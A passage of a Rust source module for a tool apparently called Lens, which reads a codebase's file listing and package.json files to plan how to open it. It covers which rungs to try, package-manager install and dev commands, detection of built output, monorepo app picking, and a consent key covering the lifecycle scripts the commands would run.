//! The probe (lens-open-anything §1.1, work package L1): read file names and a few small files,
//! never run anything, and decide how to open a codebase — the **open plan**.
//!
//! [`scan`] reads a folder into a [`Listing`] (names, kinds, modification times, and the text of
//! the few small files the plan needs); [`plan`] is a pure function of a listing, so every corpus
//! shape is a fixture test with no files, network or builds. The plan lists the rungs to try
//! (§1.2: url → static → fresh built output → dev → build + serve → ask) and the exact commands
//! it would run in the codebase's folder.
//!
//! Framework knowledge only picks port flags, the build's output flag and the status line; an
//! unknown stack still opens (its own scripts, the URL it prints, the pages it serves).

use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, VecDeque};
use std::path::Path;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

/// What the person gave Lens to open.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum Input {
    /// A running app's address (http or https).
    Url(String),
    /// One `.html` file (its folder is served; the file is the first page).
    HtmlFile(String),
    /// A folder: a codebase, a built site or plain HTML.
    Folder,
}

/// One file or folder of a listing, relative to the codebase root with `/` separators.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Entry {
    pub path: String,
    pub dir: bool,
    /// Modification time, Unix epoch milliseconds.
    pub mtime: u64,
}

/// A codebase as the probe sees it.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Listing {
    /// The folder's own name (the project's name).
    pub name: String,
    pub entries: Vec<Entry>,
    /// The text of the small files the plan reads (`package.json`s, workspace files), by path.
    pub files: BTreeMap<String, String>,
    /// Now, Unix epoch milliseconds (ages are relative to it; fixed in tests).
    pub now: u64,
    /// The scan stopped at its bound ([`MAX_ENTRIES`], [`MAX_SCAN_TIME`]).
    pub truncated: bool,
}

/// A listing reads at most this many entries, for at most [`MAX_SCAN_TIME`] (enough for any
/// app's sources, read breadth first so the top of the tree always is; a bigger tree is a
/// monorepo whose app the plan finds near the top anyway, or a folder such as a home folder that
/// isn't one codebase).
pub const MAX_ENTRIES: usize = 20_000;
pub const MAX_SCAN_TIME: Duration = Duration::from_millis(300);
/// Folders a listing never enters: dependencies, VCS, caches, build tools' own folders.
const SKIP_DIRS: &[&str] =
    &["node_modules", ".git", ".hg", ".svn", "bower_components", "vendor", "target", "__pycache__", "venv", "Pods"];
/// Hidden folders that are build output (§1.1), entered although hidden.
const HIDDEN_OUTPUT: &[&str] = &[".output", ".vitepress"];
/// Install markers inside `node_modules` (written by the package managers on every install).
const INSTALL_MARKERS: &[&str] =
    &[".package-lock.json", ".modules.yaml", ".yarn-state.yml", ".yarn-integrity", ".bun-tag"];
/// Small files whose text the plan reads.
const READ_FILES: &[&str] = &["package.json", "pnpm-workspace.yaml", "lerna.json", ".env.example", ".env.sample"];

/// Read `dir` into a listing: names and times of everything outside dependency and VCS folders,
/// the install markers of each `node_modules`, and the text of `package.json` and workspace files
/// (bounded: [`MAX_ENTRIES`], [`MAX_SCAN_TIME`]).
pub fn scan(dir: &Path) -> std::io::Result<Listing> {
    scan_within(dir, MAX_ENTRIES, MAX_SCAN_TIME)
}

/// [`scan`] with its bounds: at most `max_entries` entries, for at most `max_time`, breadth first.
pub fn scan_within(dir: &Path, max_entries: usize, max_time: Duration) -> std::io::Result<Listing> {
    let until = Instant::now() + max_time;
    let name = dir.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| "codebase".into());
    let mut l = Listing { name, now: now_ms(), ..Default::default() };
    let mut queue = VecDeque::from([(dir.to_path_buf(), String::new())]);
    while let Some((abs, rel)) = queue.pop_front() {
        let Ok(read) = std::fs::read_dir(&abs) else { continue };
        for e in read.flatten() {
            if l.entries.len() >= max_entries || Instant::now() >= until {
                l.truncated = true;
                return Ok(l);
            }
            let fname = e.file_name().to_string_lossy().into_owned();
            let path = if rel.is_empty() { fname.clone() } else { format!("{rel}/{fname}") };
            let Ok(meta) = e.metadata() else { continue };
            let mtime = meta.modified().ok().map(ms_of).unwrap_or(0);
            let is_dir = meta.is_dir();
            l.entries.push(Entry { path: path.clone(), dir: is_dir, mtime });
            if is_dir {
                if fname == "node_modules" {
                    for m in INSTALL_MARKERS {
                        if let Ok(mm) = std::fs::metadata(e.path().join(m)) {
                            let mtime = mm.modified().ok().map(ms_of).unwrap_or(0);
                            l.entries.push(Entry { path: format!("{path}/{m}"), dir: false, mtime });
                        }
                    }
                    continue;
                }
                let hidden = fname.starts_with('.') && !HIDDEN_OUTPUT.contains(&fname.as_str());
                if !hidden && !SKIP_DIRS.contains(&fname.as_str()) {
                    queue.push_back((e.path(), path));
                }
            } else if READ_FILES.contains(&fname.as_str())
                && meta.len() < 512 * 1024
                && depth(&path) <= 3
                && let Ok(text) = std::fs::read_to_string(e.path())
            {
                l.files.insert(path, text);
            }
        }
    }
    Ok(l)
}

fn ms_of(t: SystemTime) -> u64 {
    t.duration_since(UNIX_EPOCH).map(|d| d.as_millis() as u64).unwrap_or(0)
}

pub fn now_ms() -> u64 {
    ms_of(SystemTime::now())
}

fn depth(path: &str) -> usize {
    path.matches('/').count()
}

/// The rungs of the opening ladder (§1.2).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum Rung {
    Url,
    Static,
    Built,
    Dev,
    Build,
    Ask,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum Pm {
    Npm,
    Pnpm,
    /// Yarn 1 (classic).
    Yarn,
    /// Yarn 2+ (`.yarnrc.yml`, or `packageManager: yarn@2+`).
    YarnBerry,
    Bun,
}

impl Pm {
    pub fn program(self) -> &'static str {
        match self {
            Pm::Npm => "npm",
            Pm::Pnpm => "pnpm",
            Pm::Yarn | Pm::YarnBerry => "yarn",
            Pm::Bun => "bun",
        }
    }

    /// The install that keeps the lockfile as it is; with no lockfile, one that doesn't write
    /// one. `None`: this package manager can't install without writing a lockfile (Yarn 2+ always
    /// writes `yarn.lock`), so Lens doesn't install.
    fn install(self, locked: bool) -> Option<Vec<&'static str>> {
        Some(match (self, locked) {
            (Pm::Npm, true) => vec!["ci"],
            (Pm::Npm, false) => vec!["install", "--no-package-lock"],
            (Pm::Pnpm, true) => vec!["install", "--frozen-lockfile"],
            (Pm::Pnpm, false) => vec!["install", "--lockfile=false"],
            (Pm::Yarn, true) => vec!["install", "--frozen-lockfile"],
            (Pm::Yarn, false) => vec!["install", "--no-lockfile"],
            (Pm::YarnBerry, true) => vec!["install", "--immutable"],
            (Pm::YarnBerry, false) => return None,
            (Pm::Bun, true) => vec!["install", "--frozen-lockfile"],
            (Pm::Bun, false) => vec!["install", "--no-save"],
        })
    }

    /// The package's own scripts an install runs by itself (lifecycle scripts).
    fn install_hooks(self) -> &'static [&'static str] {
        match self {
            Pm::Npm => &["preinstall", "install", "postinstall", "prepublish", "preprepare", "prepare", "postprepare"],
            Pm::Yarn => &["preinstall", "install", "postinstall", "prepublish", "prepare"],
            Pm::YarnBerry => &["preinstall", "install", "postinstall"],
            Pm::Pnpm | Pm::Bun => &["preinstall", "install", "postinstall", "prepare"],
        }
    }

    /// Whether `run <script>` also runs `pre<script>` and `post<script>` (Yarn 2+ doesn't; pnpm
    /// only with a setting, counted as if it did).
    fn runs_pre_post(self) -> bool {
        self != Pm::YarnBerry
    }
}

/// Frameworks the plan knows (only for port flags, the build's output flag and the line).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum Framework {
    Next,
    Nuxt,
    SvelteKit,
    Astro,
    Angular,
    ReactRouter,
    Remix,
    SolidStart,
    Qwik,
    Gatsby,
    Eleventy,
    VitePress,
    Docusaurus,
    Vite,
    /// A server app (Express, Koa, Fastify…): runs its own script with `PORT`.
    Express,
}

impl Framework {
    pub fn label(self) -> &'static str {
        match self {
            Framework::Next => "Next.js",
            Framework::Nuxt => "Nuxt",
            Framework::SvelteKit => "SvelteKit",
            Framework::Astro => "Astro",
            Framework::Angular => "Angular",
            Framework::ReactRouter => "React Router",
            Framework::Remix => "Remix",
            Framework::SolidStart => "SolidStart",
            Framework::Qwik => "Qwik City",
            Framework::Gatsby => "Gatsby",
            Framework::Eleventy => "Eleventy",
            Framework::VitePress => "VitePress",
            Framework::Docusaurus => "Docusaurus",
            Framework::Vite => "Vite",
            Framework::Express => "Express",
        }
    }

    /// By dependency, most specific first (a Nuxt app depends on vite too).
    const BY_DEP: &[(&str, Framework)] = &[
        ("next", Framework::Next),
        ("nuxt", Framework::Nuxt),
        ("@sveltejs/kit", Framework::SvelteKit),
        ("astro", Framework::Astro),
        ("@angular/core", Framework::Angular),
        ("@react-router/dev", Framework::ReactRouter),
        ("@remix-run/dev", Framework::Remix),
        ("@solidjs/start", Framework::SolidStart),
        ("@builder.io/qwik-city", Framework::Qwik),
        ("gatsby", Framework::Gatsby),
        ("@11ty/eleventy", Framework::Eleventy),
        ("vitepress", Framework::VitePress),
        ("@docusaurus/core", Framework::Docusaurus),
        ("vite", Framework::Vite),
        ("express", Framework::Express),
        ("fastify", Framework::Express),
        ("koa", Framework::Express),
    ];

    /// The CLI a plain dev script starts with (`"dev": "vite"`): only then does Lens add its
    /// port flags (a custom script gets `PORT` and is read for the URL it prints).
    fn cli(self) -> &'static [&'static str] {
        match self {
            Framework::Next => &["next"],
            Framework::Nuxt => &["nuxt", "nuxi"],
            Framework::SvelteKit | Framework::Vite | Framework::Qwik => &["vite"],
            Framework::Astro => &["astro"],
            Framework::Angular => &["ng"],
            Framework::ReactRouter => &["react-router"],
            Framework::Remix => &["remix"],
            Framework::SolidStart => &["vinxi"],
            Framework::Gatsby => &["gatsby"],
            Framework::Eleventy => &["eleventy", "npx @11ty/eleventy"],
            Framework::VitePress => &["vitepress"],
            Framework::Docusaurus => &["docusaurus"],
            Framework::Express => &[],
        }
    }

    /// How its dev server takes a port (§1.3).
    fn port_flags(self) -> &'static [&'static str] {
        match self {
            Framework::Vite | Framework::SvelteKit | Framework::Qwik | Framework::ReactRouter | Framework::Remix => {
                &["--port", PORT, "--strictPort"]
            }
            Framework::Next | Framework::Gatsby => &["-p", PORT],
            _ => &["--port", PORT],
        }
    }

    /// The flag that sends its build somewhere else (so a build never writes into the codebase);
    /// `None`: Lens doesn't build it (it opens through its dev server or a built folder).
    fn out_dir_flag(self) -> Option<&'static str> {
        match self {
            Framework::Vite | Framework::Astro | Framework::Qwik => Some("--outDir"),
            Framework::Eleventy => Some("--output"),
            _ => None,
        }
    }
}

/// Stands for the free port a run picks (shown as `<port>` in the commands).
pub const PORT: &str = "{port}";
/// Stands for the run's build folder under vanGogh's cache (shown as `<build dir>`).
pub const OUT: &str = "{out}";

/// A command the plan runs in the codebase's folder.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Cmd {
    pub program: String,
    pub args: Vec<String>,
}

impl Cmd {
    fn new(program: &str, args: &[&str]) -> Cmd {
        Cmd { program: program.into(), args: args.iter().map(|a| a.to_string()).collect() }
    }

    /// Exactly as it runs, with the run's own values as `<port>` / `<build dir>`.
    pub fn display(&self) -> String {
        let mut s = self.program.clone();
        for a in &self.args {
            s.push(' ');
            let a = a.replace(PORT, "<port>").replace(OUT, "<build dir>");
            if a.contains(' ') { s.push_str(&format!("'{a}'")) } else { s.push_str(&a) }
        }
        s
    }

    /// The arguments with the run's port and build folder filled in.
    pub fn args_for(&self, port: u16, out: &Path) -> Vec<String> {
        let out = out.to_string_lossy();
        self.args.iter().map(|a| a.replace(PORT, &port.to_string()).replace(OUT, &out)).collect()
    }
}

/// An output folder that holds a built site.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Built {
    /// Relative to the codebase.
    pub dir: String,
    /// At least as new as the newest source file.
    pub fresh: bool,
    /// Milliseconds since its newest file was written.
    pub age_ms: u64,
}

/// How to open one codebase.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct OpenPlan {
    pub input: Input,
    /// The project and file name ("ankit-site").
    pub name: String,
    /// The probe line ("Astro app · npm · built 2 days ago").
    pub summary: String,
    pub rungs: Vec<Rung>,
    /// The folder the static rung serves (relative; "" = the codebase itself).
    pub static_dir: Option<String>,
    pub built: Option<Built>,
    pub install: Option<Cmd>,
    pub dev: Option<Cmd>,
    pub build: Option<Cmd>,
    /// Example environment (`.env.example`/`.env.sample`, names with their example values): a
    /// run that fails for missing variables tries again with them, in memory only.
    pub env_example: Vec<(String, String)>,
    /// What the scripts it runs say (`dev`: `vite`), so a consent covers what they do, not
    /// only their names.
    pub scripts: Vec<(String, String)>,
    /// The scripts its commands run by themselves (`postinstall`, `predev`; another workspace
    /// package's as `packages/ui postinstall`) and what they say: shown with the commands and
    /// part of the consent.
    pub lifecycle: Vec<(String, String)>,
    /// Why it won't run something it would otherwise (one plain sentence), e.g. Yarn 2+ can't
    /// install without writing a lockfile into the codebase.
    pub note: Option<String>,
    pub framework: Option<Framework>,
    pub pm: Option<Pm>,
    /// The app's folder inside a monorepo ("" = the root).
    pub app: String,
    /// A monorepo whose app isn't clear: the candidates (folders), for the ask.
    pub candidates: Vec<String>,
}

impl OpenPlan {
    /// Exactly what it would run, in order (empty: it runs nothing).
    pub fn commands(&self) -> Vec<String> {
        let mut out = vec![];
        for r in &self.rungs {
            match r {
                Rung::Dev => {
                    out.extend(self.install.iter().map(Cmd::display));
                    out.extend(self.dev.iter().map(Cmd::display));
                }
                Rung::Build => {
                    if !self.rungs.contains(&Rung::Dev) {
                        out.extend(self.install.iter().map(Cmd::display));
                    }
                    out.extend(self.build.iter().map(Cmd::display));
                }
                _ => {}
            }
        }
        out
    }

    /// Where the fallback starts in [`OpenPlan::commands`]: the commands from this index on run
    /// only if the dev server doesn't start (the build rung after the dev rung). `None`: every
    /// command runs in order.
    pub fn fallback_at(&self) -> Option<usize> {
        if !(self.rungs.contains(&Rung::Dev) && self.rungs.contains(&Rung::Build) && self.build.is_some()) {
            return None;
        }
        // The build command is the last one; everything before it is the dev rung.
        let at = self.commands().len() - 1;
        (at > 0).then_some(at)
    }

    /// What a consent covers: the commands, what the scripts they run say and the lifecycle
    /// scripts they trigger (a changed one asks again).
    pub fn consent_key(&self) -> Vec<String> {
        let mut key = self.commands();
        if !key.is_empty() {
            key.extend(self.scripts.iter().map(|(n, t)| format!("{n}: {t}")));
            key.extend(self.lifecycle.iter().map(|(n, t)| format!("{n}: {t}")));
        }
        key
    }

    /// Whether a consent the person gave (`stored`, an earlier [`OpenPlan::consent_key`]) covers
    /// this plan: everything it would run (commands, what its scripts and lifecycle scripts say)
    /// was in what they agreed to. The plan after the first open's install runs less (no install,
    /// no install hooks), so it stays covered; one that runs something new asks again.
    pub fn consented_by(&self, stored: &[String]) -> bool {
        let key = self.consent_key();
        if key.is_empty() {
            return stored.is_empty();
        }
        key.iter().all(|k| stored.contains(k))
    }

    /// [`OpenPlan::consent_key`] as one short identity (SHA-256 hex): the app sends back the one
    /// it showed, so a consent only ever runs what the person saw.
    pub fn consent_id(&self) -> String {
        crate::assets::sha256_hex(self.consent_key().join("\n").as_bytes())
    }

    /// The lifecycle scripts as the consent shows them (`postinstall: node setup.js`).
    pub fn also_runs(&self) -> Vec<String> {
        if self.commands().is_empty() {
            return vec![];
        }
        self.lifecycle.iter().map(|(n, t)| format!("{n}: {t}")).collect()
    }

    /// The plan when the person declines running the codebase's code: only the rungs that run
    /// nothing (a built folder even if it is older than the code, labelled with its age).
    pub fn declined(&self) -> OpenPlan {
        let mut p = self.clone();
        p.rungs.retain(|r| matches!(r, Rung::Url | Rung::Static | Rung::Built));
        if self.built.is_some() && !p.rungs.contains(&Rung::Built) {
            p.rungs.push(Rung::Built);
        }
        p.rungs.push(Rung::Ask);
        p.install = None;
        p.dev = None;
        p.build = None;
        p.lifecycle.clear();
        p
    }
}

/// "3 minutes ago", "2 days ago".
pub fn age(ms: u64) -> String {
    let s = ms / 1000;
    let (n, unit) = match s {
        0..60 => return "just now".into(),
        60..3600 => (s / 60, "minute"),
        3600..86_400 => (s / 3600, "hour"),
        86_400..2_592_000 => (s / 86_400, "day"),
        2_592_000..31_536_000 => (s / 2_592_000, "month"),
        _ => (s / 31_536_000, "year"),
    };
    format!("{n} {unit}{} ago", if n == 1 { "" } else { "s" })
}

/// Output folders a built site lands in (§1.1), most common first; `Some(file)`: only when that
/// file is at the app's root (Hugo's `public/`, MkDocs' `site/`).
const OUTPUT_DIRS: &[(&str, Option<&str>)] = &[
    ("dist", None),
    ("build/client", None),
    ("build", None),
    ("out", None),
    ("_site", None),
    (".output/public", None),
    ("storybook-static", None),
    (".vitepress/dist", None),
    ("docs/.vitepress/dist", None),
    ("public", Some("hugo.toml")),
    ("public", Some("hugo.yaml")),
    ("public", Some("config.toml")),
    ("site", Some("mkdocs.yml")),
];

/// Root `dev` scripts that start other scripts (never run: Lens runs the app's own).
const ORCHESTRATORS: &[&str] = &[
    "turbo",
    "nx ",
    "nx\t",
    "concurrently",
    "lerna",
    "npm-run-all",
    "run-p ",
    "pnpm -r",
    "pnpm --recursive",
    "--parallel",
    "yarn workspaces",
    "turbo-run",
];

fn json(l: &Listing, path: &str) -> Option<serde_json::Value> {
    serde_json::from_str(l.files.get(path)?).ok()
}

fn join(dir: &str, name: &str) -> String {
    if dir.is_empty() { name.to_string() } else { format!("{dir}/{name}") }
}

fn has(l: &Listing, path: &str) -> bool {
    l.entries.iter().any(|e| e.path == path)
}

fn mtime(l: &Listing, path: &str) -> Option<u64> {
    l.entries.iter().find(|e| e.path == path).map(|e| e.mtime)
}

fn under(path: &str, dir: &str) -> bool {
    dir.is_empty() || path == dir || path.starts_with(&format!("{dir}/"))
}

fn script<'a>(pkg: &'a serde_json::Value, name: &str) -> Option<&'a str> {
    pkg.get("scripts")?.get(name)?.as_str()
}

fn deps(pkg: &serde_json::Value) -> impl Iterator<Item = &str> {
    ["dependencies", "devDependencies"]
        .into_iter()
        .filter_map(|k| pkg.get(k)?.as_object())
        .flat_map(|o| o.keys().map(String::as_str))
}

fn framework_of(pkg: &serde_json::Value) -> Option<Framework> {
    let d: Vec<&str> = deps(pkg).collect();
    Framework::BY_DEP.iter().find(|(dep, _)| d.contains(dep)).map(|(_, f)| *f)
}

/// The package manager: `packageManager` (corepack) first, then the lockfile at the root.
fn package_manager(l: &Listing, root_pkg: Option<&serde_json::Value>) -> (Pm, Option<String>) {
    if let Some(pm) = root_pkg.and_then(|p| p.get("packageManager")).and_then(|v| v.as_str()) {
        let (name, version) = pm.split_once('@').unwrap_or((pm, ""));
        let major: u32 = version.split('.').next().and_then(|v| v.parse().ok()).unwrap_or(0);
        let pm = match name {
            "pnpm" => Some(Pm::Pnpm),
            "yarn" if major >= 2 => Some(Pm::YarnBerry),
            "yarn" => Some(Pm::Yarn),
            "bun" => Some(Pm::Bun),
            "npm" => Some(Pm::Npm),
            _ => None,
        };
        if let Some(pm) = pm {
            return (pm, lockfile(l, pm));
        }
    }
    for (file, pm) in [
        ("pnpm-lock.yaml", Pm::Pnpm),
        ("yarn.lock", Pm::Yarn),
        ("package-lock.json", Pm::Npm),
        ("bun.lock", Pm::Bun),
        ("bun.lockb", Pm::Bun),
        ("npm-shrinkwrap.json", Pm::Npm),
    ] {
        if has(l, file) {
            let pm = if pm == Pm::Yarn && has(l, ".yarnrc.yml") { Pm::YarnBerry } else { pm };
            return (pm, Some(file.to_string()));
        }
    }
    (Pm::Npm, None)
}

fn lockfile(l: &Listing, pm: Pm) -> Option<String> {
    let names: &[&str] = match pm {
        Pm::Pnpm => &["pnpm-lock.yaml"],
        Pm::Yarn | Pm::YarnBerry => &["yarn.lock"],
        Pm::Npm => &["package-lock.json", "npm-shrinkwrap.json"],
        Pm::Bun => &["bun.lock", "bun.lockb"],
    };
    names.iter().find(|n| has(l, n)).map(|n| n.to_string())
}

/// Packages need installing: no `node_modules` (nor Yarn Plug'n'Play's `.pnp.cjs`), or the last
/// install is older than the lockfile.
fn needs_install(l: &Listing, lock: Option<&str>) -> bool {
    let nm = mtime(l, "node_modules").map(|nm| {
        INSTALL_MARKERS.iter().filter_map(|m| mtime(l, &format!("node_modules/{m}"))).max().unwrap_or(nm).max(nm)
    });
    let Some(installed) = nm.into_iter().chain(mtime(l, ".pnp.cjs")).max() else { return true };
    lock.and_then(|f| mtime(l, f)).is_some_and(|locked| locked > installed)
}

/// The lifecycle scripts the plan's commands trigger: an install runs the root's install hooks
/// (and, in a monorepo, every workspace package's), `run <script>` the app's `pre`/`post` scripts.
fn lifecycle_of(
    l: &Listing,
    pm: Pm,
    install: bool,
    workspaces: bool,
    app: &str,
    run: &[&str],
) -> Vec<(String, String)> {
    let label = |dir: &str, hook: &str| if dir.is_empty() { hook.to_string() } else { format!("{dir} {hook}") };
    let mut out = vec![];
    let mut push = |dir: &str, hook: &str| {
        if let Some(pkg) = json(l, &join(dir, "package.json"))
            && let Some(text) = script(&pkg, hook)
        {
            out.push((label(dir, hook), text.to_string()));
        }
    };
    if install {
        // The root, then the other packages of the listing (workspaces), in path order.
        let dirs = l
            .files
            .keys()
            .filter_map(|p| if p == "package.json" { Some("") } else { p.strip_suffix("/package.json") })
            .filter(|d| workspaces || d.is_empty());
        let mut dirs: Vec<&str> = dirs.collect();
        dirs.sort_by_key(|d| (!d.is_empty(), *d));
        for dir in dirs {
            for hook in pm.install_hooks() {
                push(dir, hook);
            }
        }
    }
    if pm.runs_pre_post() {
        for name in run {
            for hook in [format!("pre{name}"), format!("post{name}")] {
                push(app, &hook);
            }
        }
    }
    out
}

/// The built output under `app` with at least one `.html`, and whether it is as new as the code.
fn built_output(l: &Listing, app: &str) -> Option<Built> {
    let mut found: Option<(String, u64, bool)> = None; // (dir, newest mtime, has index.html)
    for (dir, needs) in OUTPUT_DIRS {
        if needs.is_some_and(|f| !has(l, &join(app, f))) {
            continue;
        }
        let dir = join(app, dir);
        if !l.entries.iter().any(|e| e.dir && e.path == dir) {
            continue;
        }
        let inside = l.entries.iter().filter(|e| !e.dir && under(&e.path, &dir));
        let (mut html, mut newest) = (0, 0);
        for e in inside {
            newest = newest.max(e.mtime);
            html += usize::from(e.path.ends_with(".html"));
        }
        if html == 0 {
            continue;
        }
        let index = has(l, &format!("{dir}/index.html"));
        // A folder with an index.html wins over one without; otherwise the first in the list.
        if found.as_ref().is_none_or(|f| index && !f.2) {
            found = Some((dir, newest, index));
        }
    }
    let (dir, newest, _) = found?;
    let outputs: Vec<String> = OUTPUT_DIRS.iter().map(|(d, _)| join(app, d)).collect();
    let source_newest = l
        .entries
        .iter()
        .filter(|e| !e.dir && under(&e.path, app))
        // Not dependencies, not inside hidden folders (caches such as `.astro/`, `.next/`).
        .filter(|e| {
            let dirs = e.path.rsplit_once('/').map_or("", |(d, _)| d);
            !dirs.split('/').any(|seg| seg == "node_modules" || seg.starts_with('.'))
        })
        .filter(|e| !outputs.iter().any(|o| under(&e.path, o)))
        .map(|e| e.mtime)
        .max()
        .unwrap_or(0);
    Some(Built { dir, fresh: newest >= source_newest, age_ms: l.now.saturating_sub(newest) })
}

/// The app's folder in a monorepo (§1.3): workspace packages with a dev/start/serve script and a
/// framework (or an `index.html`), libraries left out, scored by place and name. `Err`: the
/// candidates when no single one wins (the plan asks).
fn pick_app(l: &Listing) -> Result<Option<String>, Vec<String>> {
    let mut scored: Vec<(i32, String)> = vec![];
    for (path, _) in l.files.iter().filter(|(p, _)| p.ends_with("/package.json")) {
        let dir = path.trim_end_matches("/package.json").to_string();
        let Some(pkg) = json(l, path) else { continue };
        let runnable = ["dev", "start", "serve"].iter().any(|s| script(&pkg, s).is_some());
        let fw = framework_of(&pkg);
        let html = has(l, &join(&dir, "index.html"));
        if !runnable || (fw.is_none() && !html) {
            continue;
        }
        let library = (pkg.get("exports").is_some() || pkg.get("main").is_some()) && fw.is_none();
        if library {
            continue;
        }
        let top = dir.split('/').next().unwrap_or("");
        let base = dir.rsplit('/').next().unwrap_or("");
        let mut score = 0;
        if matches!(top, "apps" | "sites") {
            score += 2;
        }
        if matches!(base, "web" | "app" | "site" | "docs" | "www" | "website") {
            score += 1;
        }
        if ["src/pages", "pages", "app", "src/app", "src/routes", "app/routes", "app/pages"]
            .iter()
            .any(|r| l.entries.iter().any(|e| e.dir && e.path == join(&dir, r)))
        {
            score += 1;
        }
        scored.push((score, dir));
    }
    scored.sort_by(|a, b| b.0.cmp(&a.0).then(a.1.cmp(&b.1)));
    match scored.as_slice() {
        [] => Ok(None),
        [(_, only)] => Ok(Some(only.clone())),
        [(a, first), (b, _), ..] if a > b => Ok(Some(first.clone())),
        _ => Err(scored.into_iter().map(|(_, d)| d).collect()),
    }
}

/// `pnpm --filter web run dev`, `npm run dev -w apps/web`, … (always run at the codebase root).
fn run_script(pm: Pm, app: &str, app_name: &str, script: &str, extra: &[&str]) -> Cmd {
    let mut args: Vec<&str> = vec![];
    match (pm, app.is_empty()) {
        (_, true) => args.extend(["run", script]),
        (Pm::Pnpm, false) => args.extend(["--filter", app_name, "run", script]),
        (Pm::Yarn | Pm::YarnBerry, false) => args.extend(["workspace", app_name, "run", script]),
        (Pm::Npm, false) => args.extend(["run", script, "-w", app]),
        (Pm::Bun, false) => args.extend(["run", "--cwd", app, script]),
    }
    if !extra.is_empty() {
        if pm == Pm::Npm {
            args.push("--");
        }
        args.extend(extra);
    }
    Cmd::new(pm.program(), &args)
}

/// A script that is just the framework's CLI (`vite`, `astro dev`), with nothing chained.
fn plain_cli(script: &str, fw: Framework) -> bool {
    let s = script.trim();
    !s.contains("&&")
        && !s.contains(';')
        && !s.contains('|')
        && fw.cli().iter().any(|c| s == *c || s.starts_with(&format!("{c} ")))
}

/// `KEY=value` lines (comments and blanks skipped, quotes taken off).
pub fn parse_env(text: &str) -> Vec<(String, String)> {
    text.lines()
        .filter_map(|l| {
            let l = l.trim();
            let l = l.strip_prefix("export ").unwrap_or(l);
            if l.starts_with('#') {
                return None;
            }
            let (k, v) = l.split_once('=')?;
            let k = k.trim();
            if k.is_empty() || !k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
                return None;
            }
            let v = v.trim();
            let v = v
                .strip_prefix('"')
                .and_then(|v| v.strip_suffix('"'))
                .or_else(|| v.strip_prefix('\'').and_then(|v| v.strip_suffix('\'')))
                .unwrap_or(v);
            Some((k.to_string(), v.to_string()))
        })
        .collect()
}

/// The open plan for an input (a pure function: see the module docs).
pub fn plan(input: &Input, l: &Listing) -> OpenPlan {
    let mut p = OpenPlan {
        input: input.clone(),
        name: l.name.clone(),
        summary: String::new(),
        rungs: vec![],
        static_dir: None,
        built: None,
        install: None,
        dev: None,
        build: None,
        env_example: vec![],
        scripts: vec![],
        lifecycle: vec![],
        note: None,
        framework: None,
        pm: None,
        app: String::new(),
        candidates: vec![],
    };
    match input {
        Input::Url(url) => {
            p.summary = format!("Running app at {url}");
            p.rungs = vec![Rung::Url];
            return p;
        }
        Input::HtmlFile(file) => {
            p.name = file.rsplit('/').next().unwrap_or(file).trim_end_matches(".html").to_string();
            p.summary = format!("HTML page `{file}`");
            p.static_dir = Some(String::new());
            p.rungs = vec![Rung::Static];
            return p;
        }
        Input::Folder => {}
    }
    let root_pkg = json(l, "package.json");
    let root_dev: Option<String> =
        root_pkg.as_ref().and_then(|pk| ["dev", "start"].iter().find_map(|s| script(pk, s))).map(str::to_string);
    let html_pages = l.entries.iter().filter(|e| !e.dir && !e.path.contains('/') && e.path.ends_with(".html")).count();
    // A plain HTML folder: pages at the top and no dev server of its own (a gulp-only package.json too).
    if html_pages > 0 && root_dev.is_none() {
        p.summary = format!("HTML site · {html_pages} page{}", if html_pages == 1 { "" } else { "s" });
        p.static_dir = Some(String::new());
        p.rungs = vec![Rung::Static];
        return p;
    }
    let Some(root_pkg) = root_pkg else {
        // No package.json and no pages at the top: maybe a generator's output folder.
        if let Some(b) = built_output(l, "") {
            p.summary = format!("Built site in `{}/` · built {}", b.dir, age(b.age_ms));
            p.built = Some(b);
            p.rungs = vec![Rung::Built, Rung::Ask];
        } else {
            p.summary = "No web project found here".into();
            p.rungs = vec![Rung::Ask];
        }
        return p;
    };
    let (pm, lock) = package_manager(l, Some(&root_pkg));
    p.pm = Some(pm);
    let workspaces = root_pkg.get("workspaces").is_some()
        || ["pnpm-workspace.yaml", "turbo.json", "nx.json", "lerna.json", "rush.json"].iter().any(|f| has(l, f));
    let orchestrated = root_dev.is_none_or(|s| ORCHESTRATORS.iter().any(|o| s.contains(o)));
    let (app, app_pkg) = if workspaces && orchestrated {
        match pick_app(l) {
            Ok(Some(dir)) => {
                let pkg = json(l, &join(&dir, "package.json")).unwrap_or_default();
                (dir, pkg)
            }
            Ok(None) => (String::new(), root_pkg.clone()),
            Err(candidates) => {
                p.summary = format!(
                    "Monorepo with {} apps: {}",
                    candidates.len(),
                    candidates.iter().map(|c| format!("`{c}`")).collect::<Vec<_>>().join(", ")
                );
                p.built = None;
                p.candidates = candidates;
                p.rungs = vec![Rung::Ask];
                return p;
            }
        }
    } else {
        (String::new(), root_pkg.clone())
    };
    let app_name = app_pkg.get("name").and_then(|v| v.as_str()).unwrap_or(&app).to_string();
    p.app = app.clone();
    let fw = framework_of(&app_pkg);
    p.framework = fw;
    let dev_script = ["dev", "start", "serve"].iter().find(|s| script(&app_pkg, s).is_some()).copied();
    let mut runnable = true;
    if needs_install(l, lock.as_deref()) {
        match pm.install(lock.is_some()) {
            Some(args) => p.install = Some(Cmd::new(pm.program(), &args)),
            // Its scripts would only stop on missing packages: nothing to run, only what runs nothing.
            None => {
                runnable = false;
                p.note = Some(
                    "Its packages aren't installed, and Yarn can't install them without writing a `yarn.lock` into the codebase"
                        .into(),
                );
            }
        }
